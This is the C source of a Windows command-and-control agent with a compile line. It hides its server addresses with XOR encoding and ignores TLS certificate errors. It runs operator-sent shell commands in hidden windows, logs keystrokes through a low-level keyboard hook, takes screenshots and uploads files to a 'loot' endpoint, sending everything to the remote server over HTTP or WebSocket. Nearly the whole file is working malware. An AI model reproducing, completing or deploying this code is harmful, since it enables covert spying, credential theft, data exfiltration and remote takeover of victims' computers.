// Windows C2 Agent - WinHTTP Version (Native TLS)
// Compile: x86_64-w64-mingw32-gcc -o agent.exe obsf_agent_windows.c cJSON.c -lws2_32 -lwinhttp -lgdi32 -lcrypt32 -ladvapi32 -lshlwapi -I.

#define _WIN32_WINNT 0x0602 // Target Windows 8+ for WebSockets
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include <shlobj.h>
#include "cJSON.h"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")

#define POLL_INTERVAL_MS 3000
#define KEYLOG_BUFFER_SIZE 8192

// --- OBFUSCATION PLACEHOLDERS ---
unsigned char HTTP_URL_ENC[] = { 0xD1, 0xCD, 0xCD, 0xC9, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 };
unsigned char WS_URL_ENC[] = { 0xCE, 0xCA, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 };
unsigned char KEY = 0xB9;

char C2_HTTP_URL[256];
char C2_WS_URL[256];

// --- GLOBALS ---
HINTERNET hSession = NULL;
char AGENT_ID[64] = {0};
char HOSTNAME[256] = {0};
char USERNAME[256] = {0};

// Keylogger state
volatile int keylog_active = 0;
HHOOK keyboard_hook = NULL;
char keylog_buffer[KEYLOG_BUFFER_SIZE];
size_t keylog_pos = 0;

// Real-time WebSocket state
volatile int realtime_mode = 0;
HINTERNET hWebSocket = NULL;

void DownloadFile(const char *remote_path);
void TakeScreenshot();
void SendResult(const char *id, const char *output, const char *status);

// --- UTILS ---

// Helper: Parse URL struct
typedef struct {
    char host[256];
    int port;
    char path[256];
    int is_ssl;
} URL_PARTS;

void ParseURL(const char *url, URL_PARTS *parts) {
    char *p = (char*)url;
    parts->is_ssl = 0;
    parts->port = 80;
    
    if (strstr(p, "https://") == p) {
        parts->is_ssl = 1;
        parts->port = 443;
        p += 8;
    } else if (strstr(p, "http://") == p) {
        p += 7;
    } else if (strstr(p, "wss://") == p) {
        parts->is_ssl = 1;
        parts->port = 443;
        p += 6;
    } else if (strstr(p, "ws://") == p) {
        p += 5;
    }
    
    // Extract Host
    char *slash = strchr(p, '/');
    if (slash) {
        size_t len = slash - p;
        if (len > 255) len = 255;
        strncpy(parts->host, p, len);
        parts->host[len] = '\0';
        strcpy(parts->path, slash);
    } else {
        strcpy(parts->host, p);
        strcpy(parts->path, "/");
    }
}

// Helper: Base64 Encode
static const char base64_chars[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
char* base64_encode(const unsigned char *data, size_t input_length) {
    size_t output_length = 4 * ((input_length + 2) / 3);
    char *encoded = (char*)malloc(output_length + 1);
    
    for (size_t i = 0, j = 0; i < input_length;) {
        uint32_t octet_a = i < input_length ? data[i++] : 0;
        uint32_t octet_b = i < input_length ? data[i++] : 0;
        uint32_t octet_c = i < input_length ? data[i++] : 0;
        uint32_t triple = (octet_a << 16) + (octet_b << 8) + octet_c;
        encoded[j++] = base64_chars[(triple >> 18) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 12) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 6) & 0x3F];
        encoded[j++] = base64_chars[triple & 0x3F];
    }
    
    int mod = input_length % 3;
    if (mod == 1) { encoded[output_length - 2] = '='; encoded[output_length - 1] = '='; }
    else if (mod == 2) { encoded[output_length - 1] = '='; }
    encoded[output_length] = '\0';
    return encoded;
}

// Helper: XOR Decrypt
void xor_decrypt(char *dst, const unsigned char *src, unsigned char key) {
    int i = 0;
    while(src[i] != 0x00 && i < 255) { dst[i] = src[i] ^ key; i++; }
    dst[i] = '\0';
}

// --- WINHTTP REQUEST HELPER ---
char* HTTP_Request(const char *url_str, const char *method, const char *data) {
    URL_PARTS p;
    ParseURL(url_str, &p);
    
    if (!hSession) return NULL;

    // Convert Host to WideChar
    WCHAR wHost[256];
    MultiByteToWideChar(CP_ACP, 0, p.host, -1, wHost, 256);
    HINTERNET hConnect = WinHttpConnect(hSession, wHost, p.port, 0);
    if(!hConnect) return NULL;
    
    // Convert Path
    WCHAR wPath[256];
    MultiByteToWideChar(CP_ACP, 0, p.path, -1, wPath, 256);
    
    // Convert Method
    WCHAR wMethod[16];
    MultiByteToWideChar(CP_ACP, 0, method, -1, wMethod, 16);
    
    DWORD flags = p.is_ssl ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, wMethod, wPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    
    if(!hRequest) { WinHttpCloseHandle(hConnect); return NULL; }
    
    // Skip SSL Cert Check
    if(p.is_ssl) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
    }
    
    // Headers
    LPCWSTR headers = L"Content-Type: application/json\r\n";
    
    BOOL bResults = WinHttpSendRequest(hRequest, headers, -1L, (LPVOID)data, data ? strlen(data) : 0, data ? strlen(data) : 0, 0);
    
    if(bResults) bResults = WinHttpReceiveResponse(hRequest, NULL);
    
    char *response = NULL;
    if(bResults) {
        DWORD dwSize = 0;
        WinHttpQueryDataAvailable(hRequest, &dwSize);
        if(dwSize > 0) {
            response = (char*)malloc(dwSize + 1);
            DWORD dwDownloaded = 0;
            WinHttpReadData(hRequest, (LPVOID)response, dwSize, &dwDownloaded);
            response[dwDownloaded] = '\0';
        }
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    return response;
}

// --- ASYNC COMMAND EXECUTION & CANCELLATION ---

// Global handle to currently running task (for cancellation)
volatile HANDLE hChildProc = NULL;
volatile BOOL is_task_running = 0;

typedef struct {
    char cmd[4096];
    char id[64];
} CmdParams;

DWORD WINAPI CommandThread(LPVOID param) {
    CmdParams *p = (CmdParams*)param;
    char *output = (char*)malloc(65536);
    output[0] = '\0';
    
    is_task_running = 1;
    
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(SECURITY_ATTRIBUTES);
    sa.bInheritHandle = TRUE;
    sa.lpSecurityDescriptor = NULL;
    
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
        SendResult(p->id, "[!] Failed to create pipe", "Error");
        free(output); free(p);
        is_task_running = 0;
        return 0;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    
    STARTUPINFO si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.hStdError = hWrite;
    si.hStdOutput = hWrite;
    si.dwFlags |= STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    
    ZeroMemory(&pi, sizeof(pi));
    
    char full_cmd[4096];
    snprintf(full_cmd, sizeof(full_cmd), "cmd.exe /c %s", p->cmd);

    if (!CreateProcess(NULL, full_cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        SendResult(p->id, "[!] Failed to start process", "Error");
        CloseHandle(hRead); CloseHandle(hWrite);
        free(output); free(p);
        is_task_running = 0;
        return 0;
    }
    
    // Set global handle for cancellation
    hChildProc = pi.hProcess;
    CloseHandle(hWrite); // Close write end in parent
    
    // Wait for completion (INFINITE - User must cancel if stuck)
    WaitForSingleObject(pi.hProcess, INFINITE);
    
    // Read Output
    DWORD read;
    char buffer[4096];
    DWORD totalRead = 0;
    
    while(ReadFile(hRead, buffer, sizeof(buffer)-1, &read, NULL) && read > 0) {
        if (totalRead + read < 65535) {
            buffer[read] = '\0';
            strcat(output, buffer);
            totalRead += read;
        } else {
            strcat(output, "\n[Trunctated]");
            break;
        }
    }
    if (strlen(output) == 0) strcpy(output, "[OK]");
    
    // Cleanup
    hChildProc = NULL; // Clear handle
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hRead);
    
    SendResult(p->id, output, "Completed");
    
    free(output);
    free(p);
    is_task_running = 0;
    return 0;
}

// --- KEYLOGGER (Simplified) ---
void SendKeylog(char *content) {
    if(!content || strlen(content) == 0) return;
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "window_title", "Windows Keylog");
    cJSON_AddStringToObject(root, "content", content);
    char *json = cJSON_PrintUnformatted(root);
    
    char url[512];
    snprintf(url, sizeof(url), "%s/keystrokes/", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp);
    
    free(json);
    cJSON_Delete(root);
}

void FlushKeylog() {
    if (keylog_pos == 0) return;
    keylog_buffer[keylog_pos] = '\0';
    SendKeylog(keylog_buffer);
    keylog_pos = 0;
    memset(keylog_buffer, 0, KEYLOG_BUFFER_SIZE);
}

// ... Hook procedures same as before ... 
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *kb = (KBDLLHOOKSTRUCT*)lParam;
        char key[32] = {0};
        BYTE keyState[256];
        GetKeyboardState(keyState);
        WORD ch;
        if (ToAscii(kb->vkCode, kb->scanCode, keyState, &ch, 0) == 1) {
            if (keylog_pos < KEYLOG_BUFFER_SIZE - 1) keylog_buffer[keylog_pos++] = (char)ch;
        } else {
             const char *special = NULL;
            switch(kb->vkCode) {
                case VK_RETURN: special = "[ENT]"; break;
                case VK_BACK: special = "[BS]"; break;
                // ... others ...
            }
            if (special && (keylog_pos + strlen(special) < KEYLOG_BUFFER_SIZE)) {
                strcpy(keylog_buffer + keylog_pos, special);
                keylog_pos += strlen(special);
            }
        }
        if (keylog_pos >= 512) FlushKeylog();
    }
    return CallNextHookEx(keyboard_hook, nCode, wParam, lParam);
}

DWORD WINAPI KeyloggerThread(LPVOID param) {
    keyboard_hook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
    MSG msg;
    while (keylog_active && GetMessage(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); }
    UnhookWindowsHookEx(keyboard_hook);
    FlushKeylog();
    return 0;
}

void StartKeylogger() { if(!keylog_active) { keylog_active=1; CreateThread(NULL,0,KeyloggerThread,NULL,0,NULL); } }
void StopKeylogger() { keylog_active=0; PostQuitMessage(0); }

// --- FILE / SCREENSHOT / PERSISTENCE ---
void SendResult(const char *id, const char *output, const char *status) {
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "output", output);
    cJSON_AddStringToObject(root, "status", status);
    char *json = cJSON_PrintUnformatted(root);
    
    char url[512];
    snprintf(url, sizeof(url), "%s/operations/result/%s", C2_HTTP_URL, id);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp);
    
    free(json);
    cJSON_Delete(root);
}

// ... (Functions like TakeScreenshot, DownloadFile, InstallPersistence are same logic, just replace MG HTTP with HTTP_Request) ...
// Copy-paste those functions but use HTTP_Request instead of mg_http_connect.

// --- MAIN LOOP ---

// Helper: Trim Whitespace In-Place
void TrimWhitespace(char *str) {
    char *end;
    
    // Trim leading space
    while(isspace((unsigned char)*str)) memmove(str, str + 1, strlen(str));

    if(*str == 0) return;

    // Trim trailing space
    end = str + strlen(str) - 1;
    while(end > str && isspace((unsigned char)*end)) end--;
    end[1] = '\0';
}

void ProcessTask(const char *raw_cmd, const char *id) {
    // Copy command to mutable buffer
    char cmd[4096];
    strncpy(cmd, raw_cmd, sizeof(cmd)-1);
    cmd[sizeof(cmd)-1] = '\0';
    
    // Trim whitespace
    TrimWhitespace(cmd);
    
    // Handle 'ls' alias
    if (_stricmp(cmd, "ls") == 0) strcpy(cmd, "dir");
    
    // Block interactive shells
    if (_stricmp(cmd, "powershell") == 0 || _stricmp(cmd, "powershell.exe") == 0 ||
        _stricmp(cmd, "cmd") == 0 || _stricmp(cmd, "cmd.exe") == 0) {
        SendResult(id, "[!] Error: Interactive shells are not supported.\n[+] Use: powershell -c \"Get-Process\"", "Error");
        return;
    }

    if (_stricmp(cmd, "KEYLOG_ON") == 0) { StartKeylogger(); SendResult(id, "Started", "Completed"); return; }
    if (_stricmp(cmd, "KEYLOG_OFF") == 0) { StopKeylogger(); SendResult(id, "Stopped", "Completed"); return; }
    if (_stricmp(cmd, "REALTIME_ON") == 0) { realtime_mode = 1; SendResult(id, "WebSocket Enabled", "Completed"); return; }
    if (_stricmp(cmd, "REALTIME_OFF") == 0) { realtime_mode = 0; SendResult(id, "WebSocket Disabled", "Completed"); return; }
    
    if (strncmp(cmd, "download ", 9) == 0) {
        DownloadFile(cmd + 9);
        SendResult(id, "File download initiated", "Completed");
        return;
    }
    
    if (strncmp(cmd, "cd ", 3) == 0) {
        char *path = cmd + 3;
        if (SetCurrentDirectory(path)) {
            char cwd[MAX_PATH];
            GetCurrentDirectory(MAX_PATH, cwd);
            char msg[MAX_PATH + 32];
            snprintf(msg, sizeof(msg), "Changed directory to: %s", cwd);
            SendResult(id, msg, "Completed");
        } else {
            SendResult(id, "[!] Failed to change directory", "Error");
        }
        return;
    }

    if (strncmp(cmd, "pwd", 3) == 0) {
        char cwd[MAX_PATH];
        if(GetCurrentDirectory(MAX_PATH, cwd)) {
            SendResult(id, cwd, "Completed");
        } else {
            SendResult(id, "[!] Failed to get CWD", "Error");
        }
        return;
    }

    if (_stricmp(cmd, "screenshot") == 0) {
        TakeScreenshot();
        SendResult(id, "Screenshot captured", "Completed");
        return;
    }

    // Spawn (Non-blocking execution)
    if (strncmp(cmd, "spawn ", 6) == 0) {
        char *prog = cmd + 6;
        STARTUPINFO si;
        PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        ZeroMemory(&pi, sizeof(pi));
        
        if (CreateProcess(NULL, prog, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            char msg[512];
            snprintf(msg, sizeof(msg), "Spawned process: %lu", pi.dwProcessId);
            SendResult(id, msg, "Completed");
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        } else {
            char msg[512];
            snprintf(msg, sizeof(msg), "Failed to spawn. Error: %lu", GetLastError());
            SendResult(id, msg, "Error");
        }
        return;
    }
    
    // Handle Cancellation
    if (_stricmp(cmd, "cancel") == 0) {
        if (hChildProc != NULL) {
            TerminateProcess(hChildProc, 1);
            SendResult(id, "Marked as completed (Process Killed)", "Completed");
        } else {
            SendResult(id, "No active command running to cancel.", "Error");
        }
        return;
    }
    
    // Normal Shell Command (Async Thread)
    if (is_task_running) {
        SendResult(id, "[!] Agent Busy. A command is already running.\nType 'cancel' to stop it.", "Error");
        return;
    }
    
    CmdParams *params = (CmdParams*)malloc(sizeof(CmdParams));
    strcpy(params->id, id);
    strcpy(params->cmd, cmd);
    CreateThread(NULL, 0, CommandThread, params, 0, NULL);
}

void PollHTTP() {
    char url[512];
    snprintf(url, sizeof(url), "%s/operations/agent/%s/pending", C2_HTTP_URL, AGENT_ID);
    char *resp = HTTP_Request(url, "GET", NULL);
    
    if (resp) {
        cJSON *json = cJSON_Parse(resp);
        if (json && cJSON_IsArray(json)) {
            cJSON *item;
            cJSON_ArrayForEach(item, json) {
                cJSON *cmd = cJSON_GetObjectItem(item, "cmd");
                cJSON *id = cJSON_GetObjectItem(item, "id");
                if(cmd && id) ProcessTask(cmd->valuestring, id->valuestring);
            }
        }
        cJSON_Delete(json);
        free(resp);
    }
}

// --- SCREENSHOT (BMP Upload) ---
void TakeScreenshot() {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    
    HDC hScreen = GetDC(NULL);
    HDC hDC = CreateCompatibleDC(hScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreen, width, height);
    SelectObject(hDC, hBitmap);
    BitBlt(hDC, 0, 0, width, height, hScreen, 0, 0, SRCCOPY);
    
    // Serialization to BMP
    BITMAP bmpScreen;
    GetObject(hBitmap, sizeof(BITMAP), &bmpScreen);
    
    BITMAPFILEHEADER   bmfHeader;
    BITMAPINFOHEADER   bi;
    
    bi.biSize = sizeof(BITMAPINFOHEADER);
    bi.biWidth = bmpScreen.bmWidth;
    bi.biHeight = bmpScreen.bmHeight;
    bi.biPlanes = 1;
    bi.biBitCount = 32;
    bi.biCompression = BI_RGB;
    bi.biSizeImage = 0;
    bi.biXPelsPerMeter = 0;
    bi.biYPelsPerMeter = 0;
    bi.biClrUsed = 0;
    bi.biClrImportant = 0;
    
    DWORD dwBmpSize = ((bmpScreen.bmWidth * bi.biBitCount + 31) / 32) * 4 * bmpScreen.bmHeight;
    HANDLE hDIB = GlobalAlloc(GHND, dwBmpSize);
    char *lpbitmap = (char *)GlobalLock(hDIB);
    GetDIBits(hScreen, hBitmap, 0, (UINT)bmpScreen.bmHeight, lpbitmap, (BITMAPINFO *)&bi, DIB_RGB_COLORS);
    
    // Add headers
    DWORD totalSize = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + dwBmpSize;
    unsigned char *bmpBuffer = (unsigned char*)malloc(totalSize);
    
    bmfHeader.bfOffBits = (DWORD)sizeof(BITMAPFILEHEADER) + (DWORD)sizeof(BITMAPINFOHEADER);
    bmfHeader.bfSize = totalSize;
    bmfHeader.bfType = 0x4D42; // BM
    bmfHeader.bfReserved1 = 0;
    bmfHeader.bfReserved2 = 0;
    
    memcpy(bmpBuffer, &bmfHeader, sizeof(BITMAPFILEHEADER));
    memcpy(bmpBuffer + sizeof(BITMAPFILEHEADER), &bi, sizeof(BITMAPINFOHEADER));
    memcpy(bmpBuffer + sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER), lpbitmap, dwBmpSize);
    
    GlobalUnlock(hDIB);
    GlobalFree(hDIB);
    DeleteObject(hBitmap);
    DeleteDC(hDC);
    ReleaseDC(NULL, hScreen);
    
    // Base64 Encode
    char *b64 = base64_encode(bmpBuffer, totalSize);
    free(bmpBuffer);
    
    if(!b64) return;
    
    // Upload
    char filename[64];
    snprintf(filename, sizeof(filename), "screenshot_%d.bmp", GetTickCount());
    
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename);
    cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "image/bmp");
    
    char *json = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    free(b64);
    
    char url[512];
    snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp);
    
    free(json);
    SendResult("screenshot", "Screenshot uploaded to Loot", "Completed");
}

// --- FILE OPERATIONS ---
void DownloadFile(const char *remote_path) {
    FILE *fp = fopen(remote_path, "rb");
    if (!fp) {
        SendResult("file_transfer", "[!] Cannot open file", "Error");
        return;
    }
    
    fseek(fp, 0, SEEK_END);
    long fsize = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    
    unsigned char *data = (unsigned char*)malloc(fsize);
    if (!data) { fclose(fp); return; }
    
    fread(data, 1, fsize, fp);
    fclose(fp);
    
    char *b64 = base64_encode(data, fsize);
    free(data);
    
    if (!b64) return;
    
    // Extract filename
    const char *filename = strrchr(remote_path, '\\');
    filename = filename ? filename + 1 : remote_path;
    
    // Create JSON for /loot/upload
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename);
    cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "application/octet-stream");
    
    char *json = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    free(b64);
    
    char url[512];
    snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp);
    
    free(json);
    char msg[512];
    snprintf(msg, sizeof(msg), "File uploaded: %s (%ld bytes)", filename, fsize);
    SendResult("file_transfer", msg, "Completed");
}

// --- WEBSOCKET SUPPORT (WinHTTP) ---
void RunWebSocket() {
    URL_PARTS p;
    ParseURL(C2_WS_URL, &p);
    
    // Connect
    WCHAR wHost[256]; MultiByteToWideChar(CP_ACP, 0, p.host, -1, wHost, 256);
    HINTERNET hConnect = WinHttpConnect(hSession, wHost, p.port, 0);
    if (!hConnect) return;
    
    // Fix path double-slash issue
    char full_path[512];
    if (strcmp(p.path, "/") == 0) {
        snprintf(full_path, sizeof(full_path), "/agents/ws/%s", AGENT_ID);
    } else {
        snprintf(full_path, sizeof(full_path), "%s/agents/ws/%s", p.path, AGENT_ID);
    }
    
    WCHAR wPath[256]; 
    MultiByteToWideChar(CP_ACP, 0, full_path, -1, wPath, 256);
    
    DWORD req_flags = p.is_ssl ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", wPath, NULL, NULL, NULL, req_flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); return; }

    // ENABLE WEBSOCKET UPGRADE
    WinHttpSetOption(hRequest, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, NULL, 0);

    // IGNORE SSL ERRORS (Fix for self-signed/tunnel certs)
    if (p.is_ssl) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
    }
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    // DEBUG: Check Status Code
    DWORD dwStatusCode = 0;
    DWORD dwSize = sizeof(dwStatusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, 
                        WINHTTP_HEADER_NAME_BY_INDEX, &dwStatusCode, &dwSize, WINHTTP_NO_HEADER_INDEX);
    
    if (dwStatusCode != 101) {
        printf("[!] WS Handshake Failed! HTTP Status: %lu\n", dwStatusCode);
        // Read response body to see why
        DWORD dataSize;
        WinHttpQueryDataAvailable(hRequest, &dataSize);
        if (dataSize > 0) {
            char *body = (char*)malloc(dataSize + 1);
            DWORD downloaded;
            WinHttpReadData(hRequest, body, dataSize, &downloaded);
            body[downloaded] = 0;
            printf("[!] Server Response: %s\n", body);
            free(body);
        }
    }
    
    hWebSocket = WinHttpWebSocketCompleteUpgrade(hRequest, 0);
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    
    if(hWebSocket) {
        printf("[+] WS Connected\n");
        BYTE buf[4096];
        DWORD len;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE type;
        
        while(realtime_mode) {
            DWORD dwError = WinHttpWebSocketReceive(hWebSocket, buf, sizeof(buf), &len, &type);
            if(dwError != ERROR_SUCCESS) {
                printf("[!] WS Receive Error: %lu\n", dwError);
                break;
            }
            if(type == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) {
                printf("[!] WS Server Closed Connection\n");
                break;
            }
            
            buf[len] = 0;
            cJSON *json = cJSON_Parse((char*)buf);
             if (json) {
                cJSON *cmd = cJSON_GetObjectItem(json, "cmd");
                cJSON *id = cJSON_GetObjectItem(json, "id");
                if (cmd && id) ProcessTask(cmd->valuestring, id->valuestring);
                cJSON_Delete(json);
            }
        }
        WinHttpWebSocketClose(hWebSocket, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
        WinHttpCloseHandle(hWebSocket);
        hWebSocket = NULL;
    } else {
        printf("[!] WS Connection Failed - Status: %lu, Error: %lu\n", dwStatusCode, GetLastError());
    }
}

int main() {
    // Decrypt
    xor_decrypt(C2_HTTP_URL, HTTP_URL_ENC, KEY);
    xor_decrypt(C2_WS_URL, WS_URL_ENC, KEY);
    
    // System Info
    DWORD size = sizeof(HOSTNAME); GetComputerName(HOSTNAME, &size);
    size = sizeof(USERNAME); GetUserName(USERNAME, &size);
    srand(GetTickCount()); snprintf(AGENT_ID, sizeof(AGENT_ID), "windows-%d", rand());
    
    // Init WinHTTP
    hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    
    // Checkin
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "id", AGENT_ID);
    cJSON_AddStringToObject(root, "hostname", HOSTNAME);
    cJSON_AddStringToObject(root, "username", USERNAME);
    cJSON_AddStringToObject(root, "os", "Windows");
    char *json = cJSON_PrintUnformatted(root);
    
    char checkin_url[512];
    snprintf(checkin_url, sizeof(checkin_url), "%s/agents/checkin", C2_HTTP_URL);
    char *resp = HTTP_Request(checkin_url, "POST", json);
    if(resp) free(resp);
    free(json); cJSON_Delete(root);
    
    printf("[+] Started ID: %s\n", AGENT_ID);
    
    while(1) {
        if(realtime_mode) {
            RunWebSocket();
            // Fallback to poll if WS fails or disconnects, then retry WS after delay
            if(realtime_mode) {
                 PollHTTP(); // Process any pending commands (like REALTIME_OFF) via ID check
                 Sleep(5000); 
            }
        } else {
            PollHTTP();
            Sleep(POLL_INTERVAL_MS);
        }
    }
    return 0;
}
